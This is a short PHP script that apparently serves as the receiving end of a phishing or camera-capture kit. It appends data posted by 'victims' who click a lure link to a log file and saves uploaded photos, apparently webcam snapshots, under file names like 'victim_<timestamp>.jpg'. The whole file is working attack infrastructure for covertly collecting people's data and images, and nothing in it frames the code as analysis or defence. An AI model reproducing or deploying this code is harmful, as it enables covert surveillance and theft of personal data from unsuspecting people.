<?php
$act = $_GET['action'] ?? '';
if (!is_dir("photos")) mkdir("photos");

if ($act === 'log') {
    $data = file_get_contents("php://input");
    $f = fopen("log.txt","a");
    fwrite($f,"\n========== NEW VICTIM CLICKED ==========\nTIME: ".date("d-m-Y H:i:s")."\n");
    fwrite($f,$data."\n");
    fclose($f);
    echo "ok";
}

if ($act === 'photo' && isset($_FILES['photo'])) {
    $name = "photos/victim_".date("d-m-Y_H-i-s").".jpg";
    move_uploaded_file($_FILES['photo']['tmp_name'], $name);
    $f = fopen("log.txt","a");
    fwrite($f,"\nPHOTO SAVED: $name\n========================================\n");
    fclose($f);
    echo "ok";
}
?>
